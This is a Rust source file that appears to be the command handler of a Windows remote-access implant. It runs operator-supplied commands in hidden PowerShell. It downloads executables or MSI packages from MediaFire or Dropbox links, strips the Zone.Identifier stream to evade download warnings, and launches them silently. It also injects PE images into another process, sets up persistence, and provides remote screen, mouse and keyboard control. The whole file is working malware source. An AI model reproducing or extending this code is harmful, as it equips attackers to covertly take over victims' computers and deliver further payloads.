use std::io::{Read, Write};
use std::os::windows::process::CommandExt;
use std::process::{Command, Stdio};
use std::time::Instant;

use windows_sys::Win32::Foundation::{GetLastError, INVALID_HANDLE_VALUE};
use windows_sys::Win32::Storage::FileSystem::{DeleteFileA, GetTempPathA};
use windows_sys::Win32::System::SystemInformation::GetTickCount64;

use crate::cfg::AgentConfig;
use crate::persist::{persist_remove, persist_try};
use crate::sync::heartbeat_tick;
use crate::util::{
    current_directory_utf8, from_wide, json_escape, json_get_int, json_get_string, set_current_directory_utf8,
    wide,
};

const CREATE_NO_WINDOW: u32 = 0x08000000;

fn trim(s: &str) -> &str {
    s.trim()
}

fn strip_quotes(s: &str) -> &str {
    let t = s.trim();
    if t.len() >= 2
        && ((t.starts_with('"') && t.ends_with('"')) || (t.starts_with('\'') && t.ends_with('\'')))
    {
        &t[1..t.len() - 1]
    } else {
        t
    }
}

fn starts_i(s: &str, pfx: &str) -> bool {
    s.len() >= pfx.len() && s[..pfx.len()].eq_ignore_ascii_case(pfx)
}

fn handle_cd(rest: &str) -> String {
    let mut arg = trim(rest).to_string();
    if starts_i(&arg, "/d") {
        arg = trim(&arg[2..]).to_string();
    }
    let arg = strip_quotes(&arg).to_string();
    if arg.is_empty() {
        return current_directory_utf8() + "\n";
    }
    if !set_current_directory_utf8(&arg) {
        return format!("cd: {arg}: {}\n", unsafe { GetLastError() });
    }
    current_directory_utf8() + "\n"
}

fn list_dir_text(path: &str) -> String {
    let mut dir = if path.is_empty() {
        current_directory_utf8()
    } else {
        path.to_string()
    };
    if dir.is_empty() {
        return "ls: no cwd\n".into();
    }
    if dir.len() == 2 && dir.ends_with(':') {
        dir.push('\\');
    }
    let mut pattern = dir.clone();
    if !pattern.ends_with('\\') && !pattern.ends_with('/') {
        pattern.push('\\');
    }
    pattern.push('*');
    let wp = wide(&pattern);
    unsafe {
        use windows_sys::Win32::Storage::FileSystem::{
            FindClose, FindFirstFileW, FindNextFileW, FILE_ATTRIBUTE_DIRECTORY, WIN32_FIND_DATAW,
        };
        let mut fd: WIN32_FIND_DATAW = std::mem::zeroed();
        let h = FindFirstFileW(wp.as_ptr(), &mut fd);
        if h == INVALID_HANDLE_VALUE {
            return "ls: not found\n".into();
        }
        let mut oss = format!("{dir}\n");
        let mut n = 0;
        loop {
            let name = from_wide(&fd.cFileName);
            if name != "." && name != ".." {
                if (fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) != 0 {
                    oss.push_str(&format!("{name}\\\n"));
                } else {
                    oss.push_str(&format!("{name}\n"));
                }
                n += 1;
                if n >= 400 {
                    oss.push_str("[truncated]\n");
                    break;
                }
            }
            if FindNextFileW(h, &mut fd) == 0 {
                break;
            }
        }
        FindClose(h);
        oss
    }
}

fn try_builtin(command: &str) -> Option<String> {
    let s = trim(command);
    if s.is_empty() || s.contains('&') || s.contains('|') {
        return None;
    }
    if starts_i(s, "pwd") && (s.len() == 3 || s.as_bytes().get(3).is_some_and(|c| c.is_ascii_whitespace())) {
        return Some(current_directory_utf8() + "\n");
    }
    let is_ls = |name: &str| {
        starts_i(s, name) && (s.len() == name.len() || s.as_bytes().get(name.len()).is_some_and(|c| c.is_ascii_whitespace()))
    };
    if is_ls("ls") || is_ls("dir") || is_ls("ll") {
        let arg = s.find(' ').map(|sp| strip_quotes(trim(&s[sp + 1..])).to_string()).unwrap_or_default();
        return Some(list_dir_text(&arg));
    }
    if starts_i(s, "cd..") && (s.len() == 4 || s.as_bytes().get(4).is_some_and(|c| c.is_ascii_whitespace())) {
        return Some(handle_cd(".."));
    }
    if starts_i(s, "chdir") && (s.len() == 5 || s.as_bytes().get(5).is_some_and(|c| c.is_ascii_whitespace())) {
        return Some(handle_cd(if s.len() > 5 { &s[5..] } else { "" }));
    }
    if starts_i(s, "cd") && (s.len() == 2 || s.as_bytes().get(2).is_some_and(|c| c.is_ascii_whitespace() || *c == b'.'))
    {
        if s.len() == 2 {
            return Some(handle_cd(""));
        }
        return Some(handle_cd(&s[2..]));
    }
    None
}

pub fn exec_shell(command: &str, max_output: usize) -> String {
    if command.is_empty() {
        return String::new();
    }
    if let Some(b) = try_builtin(command) {
        return b;
    }
    let mut child = match Command::new("powershell.exe")
        .args(["-nop", "-w", "hidden", "-Command", "-"])
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .creation_flags(CREATE_NO_WINDOW)
        .spawn()
    {
        Ok(c) => c,
        Err(_) => return format!("exec failed: {}\n", unsafe { GetLastError() }),
    };
    if let Some(mut sin) = child.stdin.take() {
        let _ = write!(sin, "{command}\nexit\n");
    }
    let start = Instant::now();
    let mut output = Vec::new();
    let mut stdout = child.stdout.take();
    let mut stderr = child.stderr.take();
    loop {
        let done = child.try_wait().ok().flatten().is_some();
        if let Some(ref mut so) = stdout {
            let mut buf = [0u8; 4096];
            if let Ok(n) = so.read(&mut buf) {
                if n > 0 && output.len() < max_output {
                    let room = max_output - output.len();
                    output.extend_from_slice(&buf[..n.min(room)]);
                }
            }
        }
        if let Some(ref mut se) = stderr {
            let mut buf = [0u8; 4096];
            if let Ok(n) = se.read(&mut buf) {
                if n > 0 && output.len() < max_output {
                    let room = max_output - output.len();
                    output.extend_from_slice(&buf[..n.min(room)]);
                }
            }
        }
        if done {
            break;
        }
        if start.elapsed().as_millis() > 30000 {
            let _ = child.kill();
            output.extend_from_slice(b"\n[timeout]\n");
            break;
        }
        crate::sleep_ms(50);
    }
    let mut text = String::from_utf8_lossy(&output).into_owned();
    if text.len() >= max_output {
        text.push_str("\n[truncated]\n");
    }
    text
}

pub fn native_exec_detach(exe: &str, args: &str) -> bool {
    if exe.is_empty() {
        return false;
    }
    let mut cmd = Command::new(exe);
    if !args.is_empty() {
        cmd.raw_arg(args);
    }
    cmd.creation_flags(CREATE_NO_WINDOW | 0x00000008 | 0x00000200)
        .stdin(Stdio::null())
        .stdout(Stdio::null())
        .stderr(Stdio::null())
        .spawn()
        .is_ok()
}

fn is_pe(b: &[u8]) -> bool {
    if b.len() < 0x40 || b[0] != b'M' || b[1] != b'Z' {
        return false;
    }
    let off = u32::from_le_bytes([b[0x3C], b[0x3D], b[0x3E], b[0x3F]]) as usize;
    off >= 0x40 && off + 4 <= b.len() && b[off] == b'P' && b[off + 1] == b'E'
}

fn is_ole(b: &[u8]) -> bool {
    b.len() >= 8 && b[0] == 0xD0 && b[1] == 0xCF && b[2] == 0x11 && b[3] == 0xE0
}

fn is_html(b: &[u8]) -> bool {
    let s = std::str::from_utf8(b).unwrap_or("").trim_start();
    let low = s.get(..16).unwrap_or(s).to_ascii_lowercase();
    low.starts_with("<!doctype") || low.starts_with("<html") || low.starts_with("<head")
}

fn html_unescape(mut u: String) -> String {
    for (a, b) in [("&amp;", "&"), ("&quot;", ""), ("&#x2F;", "/"), ("&apos;", "")] {
        u = u.replace(a, b);
    }
    u
}

fn take_url(s: &str, p: usize) -> String {
    let bytes = s.as_bytes();
    let mut e = p;
    while e < bytes.len() {
        let c = bytes[e];
        if c <= 32 || matches!(c, b'"' | b'\'' | b'<' | b'>' | b')' | b'(') {
            break;
        }
        e += 1;
    }
    s[p..e].to_string()
}

fn html_pick_direct(html: &str, page: &str) -> String {
    let mut p = 0;
    while let Some(i) = html[p..].find("https://download") {
        let abs = p + i;
        let u = html_unescape(take_url(html, abs));
        if u.contains("mediafire.com") {
            return u;
        }
        p = abs + 8;
    }
    p = 0;
    while let Some(i) = html[p..].find("/file/") {
        let abs = p + i;
        if abs > 0 && matches!(html.as_bytes()[abs - 1], b'\'' | b'"' | b'=' | b'(') {
            let rel = take_url(html, abs);
            if rel.len() > 8 && !rel.contains("..") {
                return format!("https://www.mediafire.com{rel}");
            }
        }
        p = abs + 6;
    }
    if page.contains("dropbox.com") {
        let mut u = page.to_string();
        if let Some(d) = u.find("dl=0") {
            u.replace_range(d..d + 4, "dl=1");
            return u;
        }
        if !u.contains("dl=") {
            u.push_str(if u.contains('?') { "&dl=1" } else { "?dl=1" });
            return u;
        }
    }
    String::new()
}

pub fn fetch_pe(url: &str) -> Result<Vec<u8>, String> {
    let mut cur = url.to_string();
    for _ in 0..4 {
        heartbeat_tick();
        let bin = crate::http::get_bin_max(&cur, 80 * 1024 * 1024).ok_or_else(|| "dl".to_string())?;
        if is_pe(&bin) {
            return Ok(bin);
        }
        if !is_html(&bin) {
            return Err("not_pe".into());
        }
        let html = String::from_utf8_lossy(&bin).into_owned();
        let next = html_pick_direct(&html, &cur);
        if next.is_empty() || next == cur {
            return Err("html".into());
        }
        cur = next;
    }
    Err("html".into())
}

fn download_payload_file(url: &str, dest: &str, msi: bool) -> Result<(), String> {
    let mut cur = url.to_string();
    for _ in 0..4 {
        heartbeat_tick();
        if !crate::http::download_file(&cur, dest) {
            return Err("dl".into());
        }
        let head = std::fs::read(dest).unwrap_or_default();
        let head = if head.len() > 393216 { &head[..393216] } else { &head };
        if (msi && is_ole(head)) || (!msi && is_pe(head)) {
            return Ok(());
        }
        if !is_html(head) {
            let _ = std::fs::remove_file(dest);
            return Err("not_pe".into());
        }
        let html = String::from_utf8_lossy(head).into_owned();
        let next = html_pick_direct(&html, &cur);
        let _ = std::fs::remove_file(dest);
        if next.is_empty() || next == cur {
            return Err("html".into());
        }
        cur = next;
    }
    Err("html".into())
}

fn exec_dex(url: &str, ext: &str, mode: &str) -> String {
    if url.is_empty() || !url.starts_with("http") {
        return "{\"ok\":0,\"error\":\"url\"}".into();
    }
    let msi = ext == "msi";
    let want_map = !msi && mode != "run";
    if want_map {
        let pe = match fetch_pe(url) {
            Ok(p) => p,
            Err(e) => return format!("{{\"ok\":0,\"error\":\"{}\"}}", if e.is_empty() { "dl" } else { &e }),
        };
        let pid = crate::pe::host_pid();
        let self_pid = std::process::id();
        if pid == 0 || pid == self_pid {
            return "{\"ok\":0,\"error\":\"host\"}".into();
        }
        heartbeat_tick();
        return crate::pe::map_pe_image(pid, &pe);
    }
    let mut tmp = [0u8; 260];
    let n = unsafe { GetTempPathA(260, tmp.as_mut_ptr()) };
    if n == 0 || n >= 260 {
        return "{\"ok\":0,\"error\":\"tmp\"}".into();
    }
    let mut dest = String::from_utf8_lossy(&tmp[..n as usize]).into_owned();
    if !dest.ends_with('\\') && !dest.ends_with('/') {
        dest.push('\\');
    }
    dest.push_str(&format!("{}", unsafe { GetTickCount64() }));
    dest.push_str(if msi { ".msi" } else { ".exe" });
    if let Err(e) = download_payload_file(url, &dest, msi) {
        let _ = std::fs::remove_file(&dest);
        return format!("{{\"ok\":0,\"error\":\"{}\"}}", if e.is_empty() { "dl" } else { &e });
    }
    let ads = format!("{dest}:Zone.Identifier");
    let ads_z = format!("{ads}\0");
    unsafe { DeleteFileA(ads_z.as_ptr()) };
    let started = if msi {
        native_exec_detach(
            r"C:\Windows\System32\msiexec.exe",
            &format!("/i \"{dest}\" /qn /norestart"),
        )
    } else {
        native_exec_detach(&dest, "")
    };
    if !started {
        return "{\"ok\":0,\"error\":\"exec\"}".into();
    }
    heartbeat_tick();
    "{\"ok\":1,\"op\":\"dex\"}".into()
}

pub fn dispatch(command: &str, max_output: usize) -> String {
    crate::morph::cff_enter();
    let s = trim(command);
    if s.len() >= 2 && s.starts_with('{') && s.ends_with('}') {
        let op = json_get_string(s, "op");
        return match op.as_str() {
            "dex" => exec_dex(&json_get_string(s, "url"), &json_get_string(s, "ext"), &json_get_string(s, "mode")),
            "map.pe" => {
                let mut pid = json_get_int(s, "pid", 0) as u32;
                if pid == 0 {
                    pid = crate::pe::host_pid();
                }
                crate::pe::inject_from_url("map.pe", pid, &json_get_string(s, "url"))
            }
            "persist" => {
                let on = json_get_int(s, "on", 1) != 0;
                let task = json_get_string(s, "at");
                let file = json_get_string(s, "af");
                if on {
                    if persist_try(&task, &file, 2) {
                        "{\"ok\":1,\"op\":\"persist\"}".into()
                    } else {
                        "{\"ok\":0,\"error\":\"persist\"}".into()
                    }
                } else {
                    persist_remove(&task, &file);
                    "{\"ok\":1,\"op\":\"persist\",\"on\":0}".into()
                }
            }
            "fs.list" => crate::fs::fs_list_json(&json_get_string(s, "path"), max_output),
            "fs.pwd" => format!(
                "{{\"ok\":1,\"op\":\"fs.pwd\",\"path\":\"{}\"}}",
                json_escape(&current_directory_utf8())
            ),
            "rd.frame" => crate::rd::frame_json(max_output),
            "rd.click" => crate::rd::click(json_get_int(s, "x", 0), json_get_int(s, "y", 0), json_get_int(s, "b", 1)),
            "rd.key" => crate::rd::key(json_get_int(s, "k", 0), json_get_int(s, "down", 1) != 0),
            _ => "{\"ok\":0,\"error\":\"unknown_op\"}".into(),
        };
    }
    exec_shell(command, max_output)
}

#[allow(dead_code)]
pub fn _cfg_touch(_c: &AgentConfig) {}
